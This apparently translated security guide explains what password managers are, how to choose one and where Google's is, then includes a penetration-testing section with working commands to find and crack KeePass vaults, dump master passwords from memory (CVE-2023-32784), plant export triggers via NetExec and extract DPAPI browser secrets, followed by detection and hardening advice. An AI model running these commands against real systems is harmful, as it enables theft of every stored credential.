---
title: "Password Manager: What It Is, How to Choose, Is It Safe?"
description: "Password manager explained: what it is, how it works, if it's safe, and how to choose one. Real attacks, from KeePass to Chrome, and steps to start today."
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: password-manager
keyword: password manager
ai_label: translated
---
A **password manager** is a program that keeps all your passwords in an encrypted vault, creates new ones, and fills them into sites for you. You remember just one password, the master password, and every account gets a long, unique one. It's safe for almost everyone, and much better than reusing the same password. It does have one clear weak spot: whoever gets the vault open gets everything. Here's how it works, how to pick one, and where to find Google's. Then comes the part that usually gets left out: how it gets attacked in a penetration test (a simulated, authorized attack) and what that means for you.

## What a password manager is and how it works

Think of a safe with a sheet inside for each site: address, username, password. The safe is called a *vault*, and it's an encrypted file. It opens only with the **master password**.

The master password isn't used as-is. A deliberately slow function, called a KDF (key derivation function), turns it into the key that opens the vault. For you, the wait is a split second. For someone trying millions of passwords, that split second repeats with every guess.

![What happens when you visit a website](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU2MCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtZb3UgfCBQYXNzd29yZCBtYW5hZ2VyIHwgV2Vic2l0ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBNYXN0ZXIgcGFzc3dvcmQgb3IgZmluZ2VycHJpbnQmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgVmF1bHQgb3BlbiBvbiB5b3VyIGRldmljZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBPcGVuIHRoZSBsb2dpbiBwYWdlJnF1b3Q7LCAmcXVvdDsyICZndDsgMyB8IFNhbWUgYWRkcmVzczogZmlsbHMgaW4gdGhlIHBhc3N3b3JkJnF1b3Q7LCAmcXVvdDshIDMgJmd0OyAyIHwgRGlmZmVyZW50IGFkZHJlc3M6IG5vIHN1Z2dlc3Rpb24mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTYwIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNTQ4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjU0OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjU0OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjcyLjE1ODkiIHk9IjExNCIgd2lkdGg9IjIzNy4wMTYiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBNYXN0ZXIgcGFzc3dvcmQgb3I8L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTU5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5maW5nZXJwcmludDwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE4NiIgeDI9IjI3NiIgeTI9IjE4NiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNDguNjYxNyIgeT0iMjEwIiB3aWR0aD0iMjg0LjAxIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIzMiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gVmF1bHQgb3BlbiBvbiB5b3VyIGRldmljZTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjU5IiB4Mj0iMTA1LjMzMyIgeTI9IjI1OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTY3Ljg0OCIgeT0iMjgzIiB3aWR0aD0iMjI0LjMwNCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gT3BlbiB0aGUgbG9naW4gcGFnZTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjMzMiIgeDI9IjQ1NC42NjciIHkyPSIzMzIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIyOS4wNjIiIHk9IjM1NiIgd2lkdGg9IjI4MC41NDMiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMzc4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBTYW1lIGFkZHJlc3M6IGZpbGxzIGluIHRoZTwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0MDEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnBhc3N3b3JkPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSI0MjgiIHgyPSI0NTQuNjY3IiB5Mj0iNDI4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNDguOSIgeT0iNDUyIiB3aWR0aD0iMjQwLjg2OCIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0NzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjUuIERpZmZlcmVudCBhZGRyZXNzOiBubzwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSI0OTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPnN1Z2dlc3Rpb248L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI1MjQiIHgyPSIyODQiIHkyPSI1MjQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Zb3U8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlBhc3N3b3JkPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+bWFuYWdlcjwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5XZWJzaXRlPC90ZXh0Pgo8L3N2Zz4K)

The last step matters as much as the encryption. The program compares the page's real address with the one saved. If you've landed on a well-made copy, you might still fall for it, but the manager usually won't offer anything. That silence is a warning: don't copy the password by hand.

Besides passwords, it can store [passkeys](/en/articles/passkey/) (sign-in keys that replace passwords), cards, notes, and verification codes.

## Is a password manager safe?

Yes, for most people. The UK's National Cyber Security Centre (NCSC) recommends them, and it also admits their flaws: they're an attractive target, they've been successfully attacked in the past, and it will happen again.

The right comparison isn't with perfection. It's with what you do today:

| Situation | Without a password manager | With a password manager |
| --- | --- | --- |
| A site you're signed up to gets breached | If you reused the password, they try the same pair everywhere | You change one password |
| You land on a fake login page | You decide by eye | It doesn't offer the password, because the address is different |
| Malware runs on your computer | It steals what you type and what the browser saves | It can steal everything while the vault is open |
| You forget the password | You reset it site by site | If it's the master password, you risk losing the vault |

The first row is the reason to use one. Trying stolen passwords on other sites is called credential stuffing, and it's one of the cheapest attacks there is. To check whether yours are already out there, there's [Have I Been Pwned](/en/articles/have-i-been-pwned/).

The third row is the real limit. No password manager can save you on a computer that's already infected.

### The LastPass vault thefts in 2022

It's the case to know about before you choose. On August 25, 2022, LastPass reported an intrusion into its development environment. On November 30, it reported a second one, much more serious: the thieves had taken encrypted copies of some customers' vaults and other personal data.

A stolen encrypted vault doesn't open by itself, but it can be attacked **with no limit on guesses and without anyone noticing**. According to researchers cited by KrebsOnSecurity, many victims of the later cryptocurrency thefts had three things in common:

- a weak master password;
- an old account, protected with fewer iterations (the rounds of the slow function);
- the wallet's recovery phrase saved in the notes.

In March 2025, US federal investigators wrote in a court filing that they had reached the same conclusion, in a theft of $150 million. LastPass said it had no definitive evidence of the link.

The lesson applies to any product: the vault can leak, so **the master password has to hold on its own**.

### What if I forget my master password?

It depends on the product. Where only you hold the key, support can't reopen the vault for you. Before you fill it in, look for the 'recovery' option and set up whatever it offers: a recovery code, an emergency contact, a printed sheet. Keep it somewhere locked, away from your computer.

## Google password manager: what it is and where to find it

It's the **Google Password Manager**, already built into Chrome and Android. You don't need to install anything. If Chrome asked you 'Save password?' and you said yes, you're already using it.

| Where you are | How to open it |
| --- | --- |
| Any browser | Go to `passwords.google.com` and sign in to your account |
| Chrome on a computer | Type `chrome://password-manager/settings` in the address bar |
| Chrome on a computer, from the menu | More, then **Passwords and autofill**, then **Google Password Manager** |
| Android | Settings, Google, then the password manager entry. The path varies by brand |

From there you can see saved passwords, edit them, export them, and run **Password Checkup**, which flags the ones caught in a breach.

### Is the Google password manager safe?

Passwords are encrypted in transit and on the servers. In normal mode, though, the key sits in your Google account, and Google uses it when you need your passwords. Anyone who gets into your account can reach everything.

Two settings make the difference:

1. **Two-step verification** on your Google account, ideally with a passkey or a security key.
2. **On-device encryption**, in the manager's settings. You hold the key, and Google can't read the passwords. Be careful: once it's on, it [can't be turned off](https://support.google.com/accounts/answer/11350823?hl=en), and if you lose the key, you can lose the passwords too.

### What is the Google Password Manager PIN for?

It lets you use passkeys on a new device and proves it's you. Chrome asks you to create it when you save your first passkey on a computer or an iPhone. It isn't your SIM PIN, and it isn't your Google password.

If you've forgotten it, open Chrome on a device where you've already used the manager, go to its settings, and choose **Change Google Password Manager PIN**. Nobody can tell you the old one. If you can't recover the PIN from any device, the only option left is to delete the passkeys and recreate them site by site.

## Where is the password manager on iPhone, Android, and Windows?

Every system already has one built in. To get started, that's enough, as long as your phone has a solid screen lock.

- **iPhone, iPad, and Mac**: since iOS 18 and macOS Sequoia, there's the **Passwords** app. It stores passwords, passkeys, Wi-Fi, and verification codes, and syncs them between devices with iCloud Keychain. On a PC, you can reach it through iCloud for Windows.
- **Android**: there's Google's manager. On Galaxy phones you'll also find **Samsung Pass**, which unlocks with biometrics.
- **Windows**: Microsoft Password Manager lives inside Edge and uses your Microsoft account.

If you have an iPhone and a Windows PC, or you use different browsers, it makes sense to use a separate program that works everywhere.

## How to choose the best password manager for you

We don't publish a ranking. We haven't tested every product, and a list of 'best' picks without evidence would be advertising. There are three families, though, and the right one is easy to spot.

| Type | Examples | Good if | Weak point |
| --- | --- | --- | --- |
| In the browser or system | Google, Apple, Microsoft | You want to start right away and stay in one ecosystem | Everything depends on that account |
| Separate, with online vault | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | You use different devices or share with family and colleagues | The vault sits on a company's servers, which can be breached |
| File on your device | KeePassXC, KeePass | You want full control | You do the copies and syncing yourself |

Then ask the vendor these questions. If you can't find an answer, that's information in itself:

1. Is encryption done on my device, so the company **cannot** read the vault?
2. Are site addresses and notes encrypted too, or only passwords?
3. Which KDF does it use, and with what settings? **Argon2id**, or PBKDF2 with hundreds of thousands of iterations, are good answers. Are old accounts upgraded?
4. Does it offer two-step verification with passkeys or a security key?
5. Are independent security audits published in full?
6. Can I export everything and leave?
7. How did they describe their last incident? Dates and details count for more than a 'secure' logo.

The same questions apply to Norton, Kaspersky, Avira, and Bitdefender. Being bundled with an antivirus is convenient, but it isn't proof of security.

### Free password managers: which ones are there?

Free doesn't mean worse. **KeePassXC** and **KeePass** are free and open source. The Google, Apple, and Microsoft managers don't charge a subscription. Several online services, including **Bitwarden**, have a free plan: check the site to see whether it limits the number of devices.

Always download from the vendor's site or the official store, and type the address yourself. A fake password manager is the easiest way to hand over every password in one go.

## How a password manager gets attacked in a penetration test

The encryption is almost never broken. You look for a forgotten vault, a weak master password, or a program that's already open. Everything below is done only on systems you own or with written authorization.

| What I have | Route | What I get |
| --- | --- | --- |
| Only the `.kdbx` file | keepass2john, then John or Hashcat | The master password, if it's weak |
| A memory dump with an old KeePass | CVE-2023-32784 | The master password, except for the first character |
| Write access to the user's profile | KeePass triggers before 2.54 | Plaintext export on the next open |
| A user session on Windows | Browser and DPAPI | Passwords and cookies saved in the browser |
| Only the email address | Phishing | Master password and session |

In the MITRE ATT&CK catalog this is technique **T1555.005**; the browser one is T1555.003.

### Finding KeePass vaults

KeePass is the typical case in companies, because the vault is a regular file. It ends up in shared folders, backups, and attachments.

```bash
# Linux or a mounted share: vaults and key files
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows: vaults, key files, and configuration in user folders
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Look mainly at `KeePass.config.xml`, in `AppData\Roaming\KeePass`: it remembers the last vaults opened and the associated key file. It tells you where to look even when the vault sits on a server.

With an administrator account on the machine, NetExec runs the same search remotely:

```bash
# Look for the KeePass.exe process and related files
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

A recent modification date means the vault is in use. One untouched for years may hold passwords that never changed, so check it anyway.

### Cracking a KeePass file with keepass2john and Hashcat

The vault contains what's needed to check a password. `keepass2john`, included in the Jumbo version of John the Ripper, extracts it in one line:

```bash
# From the vault to the line to crack
keepass2john Vault.kdbx > vault.hash
# If you also found the key file, add it
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# First attempt with a word list
john --format=KeePass --wordlist=words.txt vault.hash
# Show the result
john --show vault.hash
```

We created a test vault with KeePassXC and the password `autumn2024`. John found it right away:

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

The line that matters is `Cost 4`. It tells you which KDF protects the vault, and the tool depends on that:

| Start of the line | Format | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, AES-based KDF | Type 13400 |
| `$keepass$*4*` with Argon2 | KDBX 4 | Type 34300, in recent versions |
| `$keepass$*4*` with AES | KDBX 4 | Type 34301, in recent versions |

```bash
# KDBX 3 with a word list; --username skips the name keepass2john adds
hashcat -m 13400 --username vault.hash words.txt
# Word plus year: try autumn2020, autumn2021, and so on
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

The second command found `autumn2024` starting from a file with only two words. A season plus a year isn't a master password, even if it's ten characters long. Word lists, rules, and masks are explained in the [Hashcat guide](/en/articles/hashcat/).

What can go wrong:

- **`Salt-value exception` in Hashcat**: version 6.2.6 responds like this to a KDBX 4 vault with Argon2. You need a newer version, or John, which opened it in our test.
- **No result even with the right password**: the vault uses a key file. Without `-k` our test failed; with the key file it worked.
- **`john` doesn't recognize the KeePass format**: you have the base version from the distribution, and you need the Jumbo one.

### Reading the master password from memory with CVE-2023-32784

KeePass 2 up to 2.53.1 left a piece of text in memory for each character typed in the password box. Someone with a dump (a copy of memory) can rebuild the master password, except for the first character. It works even with the vault locked and, sometimes, after the program closes. A process dump, `pagefile.sys`, `hiberfil.sys`, or full RAM will do.

```powershell
# Requires .NET; the process dump can also be created from Task Manager
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

In the output, look at the characters proposed for each position: if there's more than one, the user typed more than one password. The first character has to be tried by hand. It doesn't work if the password was pasted. KeePassXC is not affected, as it's a different program. The flaw was fixed in 2.54. For getting and reading a RAM image, there's the Volatility 3 guide.

### Abusing KeePass triggers

*Triggers* are automations: 'when I open the vault, do this.' Before 2.54, they lived in the user's configuration. Anyone who could write that file added a trigger that exports everything in plaintext on the next open, without knowing the password. That's CVE-2023-24055, which the vendor disputes: as far as they're concerned, anyone who can already write to that profile has won anyway.

```bash
# The path comes from keepass_discover; CHECK tells you if a malicious trigger is already there
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Adds the export trigger, only if the engagement scope allows it
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Removes the trigger and deletes the exported file
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

The export is an `export.xml` file with all the company's passwords in plaintext, usually in `C:\Users\Public`. Don't leave it there for even a minute. Agree beforehand where it goes, and always finish with `CLEAN`.

From 2.54 on, triggers only work if they're in the configuration file set by the administrator. If the user can't write to the program folder, this route is closed.

### Passwords saved in the browser and DPAPI

On Windows, Chromium-based browsers protect passwords with DPAPI, the Windows service that encrypts secrets with the user's key. The limit is built into how it works: a program started **by that user** can ask Windows to decrypt them.

```bash
# Secrets protected by DPAPI on a remote machine, browsers included
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

You need local administrator rights. In the result, look first for VPN, email, and admin panel access. From the user's session, the same job can be done with SharpDPAPI and its SharpChrome module.

Since Chrome 127 there's one more protection, **App-Bound Encryption**: a service with system privileges checks which program is asking for the data. It started with cookies. It doesn't make theft impossible, but it forces malware to get high privileges or inject into Chrome, which means getting noticed.

### Infostealers: the most common theft

An *infostealer* is malware that, in seconds, collects browser passwords, cookies, wallets, and interesting files, and sends them to whoever controls it. It arrives with cracked programs, fake updates, and pages that ask you to paste a command.

With a separate password manager that's **locked**, it finds an encrypted vault. With the vault open, or with a keylogger recording the master password, the protection is gone. That's why auto-lock matters as much as encryption. And stolen cookies open accounts without asking for anything. After an infection, sessions need to be closed too.

### Phishing for the master password

A page copies a service's login and asks for the master password and a code. The lure is almost always an alarm: 'vault breached, verify now.' With a [proxy](/en/articles/proxy-server/) like Evilginx, the attacker passes your data on to the real site and keeps the session, even when a six-digit code is required.

In an authorized test, you measure how many people report the message, and the passwords entered aren't kept. To defend against it, the rule is one: type the master password only in the app or extension, never on a page opened from a link. Passkeys and security keys stop this attack, because they're tied to the real address. The other schemes are in the phishing guide.

### Extension clickjacking

In 2025, researcher Marek Tóth showed that a malicious page can make the box the extension injects into the site invisible. You think you're dismissing a cookie notice, but you're actually confirming that your data gets filled in. CERT/CC advisory VU#516608 confirms the problem for several products: it recommends updating the browser and extension and, if needed, limiting autofill.

The basis of the attack is the same as traditional clickjacking. Here, though, the box is part of the page, so the defenses against iframes aren't enough.

## How to detect an attack on a password manager

The useful signal is almost always the same: an unrelated program touches the vault, its configuration, or its process.

| What to look for | Where | Why |
| --- | --- | --- |
| A process opening `KeePass.exe` to read its memory | Sysmon, event 10 | Dump or key extraction |
| Creation of `.kdbx`, `.dmp`, or `export.xml` in unusual folders | Sysmon, event 11 | Copy of the vault or export |
| Searches for `*.kdbx` from the command line | Sysmon, event 1 | Hunting for vaults |
| Failed decryption in Chrome | Application log, Chrome source, event 257 | Another program trying to read the data |
| Access to the online vault from a new device | Service log | Master password or stolen session |

```powershell
# Triggers left in user configurations
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Failed checks of Chrome's protection
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

The first command should come back empty. If it finds a line, check that the user created that trigger. Event 257 can also come from a profile moved to another computer: it's a clue, not a verdict.

A simple trap: put a fake `.kdbx` file in a share, with a believable name, and set an alert for whoever opens it. Nobody has a reason to open it.

## How to protect your password vault

For you, in order of importance:

1. **A long master password, and only yours.** Six random words picked by a program, not a famous phrase.
2. **Two-step verification** on the manager's account and on the email used to recover it.
3. **Auto-lock** after a few minutes and when you close the laptop.
4. **Updates** for the program, the extension, and the browser.
5. **No recovery phrases** for crypto wallets stored in the vault.
6. **A backup copy** of the vault, encrypted, on a disconnected drive.

For a company, add KeePass 2.54 or later everywhere, an allowlist of browser extensions, users without administrator rights, and periodic searches of shares for `.kdbx`. Triggers can be disabled for everyone through the [enforced configuration file](https://keepass.info/help/kb/config_enf.html), `KeePass.config.enforced.xml`, in the program folder:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

If a vault has already leaked, changing the master password **isn't enough**: whoever has the old copy attacks it with the old password. You need to change the passwords it contains, starting with email, banking, and government services. The rest of the work is in the data breach guide.

## How to start using a password manager, step by step

You don't have to move everything on day one. Start with the accounts that matter.

1. **Pick one** using the table above, and download it from the official site.
2. **Create the master password** from six random words. Write it on paper and lock it in a secure drawer until you know it by heart.
3. **Set up recovery** and turn on two-step verification.
4. **Install the app and extension** on your phone and computer, and set auto-lock.
5. **Import browser passwords.** The exported file (CSV) is in plaintext: import it, then delete it and empty the trash.
6. **Change the important passwords**: email first, then banking, social media, and shops where your card is saved. Have them generated with 20 characters.
7. **Turn off browser saving**, so you don't end up with two separate vaults.
8. **Fix the other sites** as you log in to them.

With KeePassXC, you can take the first steps from the terminal too:

```bash
# Six random words for the master password
keepassxc-cli diceware -W 6
# Creates the vault and asks for the password
keepassxc-cli db-create -p Vault.kdbx
# Adds an account with a generated 24-character password
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Shows the protection type and the number of weak passwords
keepassxc-cli db-info Vault.kdbx
```

In our test with version 2.7.6, `db-create` used the AES-based KDF with one million rounds. If you want Argon2, which resists graphics card cracking better, create the vault from the interface and check the encryption settings.

## Password manager FAQs

### Is a browser or a separate program better?

The browser works fine if you keep it updated, lock your device, and always use the same ecosystem. A separate program is better with different devices, passwords you need to share, or a job where the Windows user is a target, because the separate program has its own password and lock.

### Can I write passwords down in a notebook?

Yes, it's less absurd than it sounds. A notebook can't be stolen over the internet. It can be lost, burned, or read by whoever gets into your home, and it won't warn you if a page is fake. It's acceptable for someone who doesn't use a program, as long as the passwords are different and the notebook stays locked at home, away from the computer. Don't write 'bank password': use a reminder only you understand.

### Should verification codes go in the same vault?

It's convenient, and it's still much better than not having them. But whoever opens the vault gets the password and the code together. For email, banking, and the manager itself, keep the second factor separate: a security key or a separate app.

## Sources

- [NCSC: what it thinks of password managers](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD: CVE-2023-32784, KeePass master password in memory](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat: hash types, with HackITA's test on invented vaults](https://hashcat.net/wiki/doku.php?id=example_hashes)
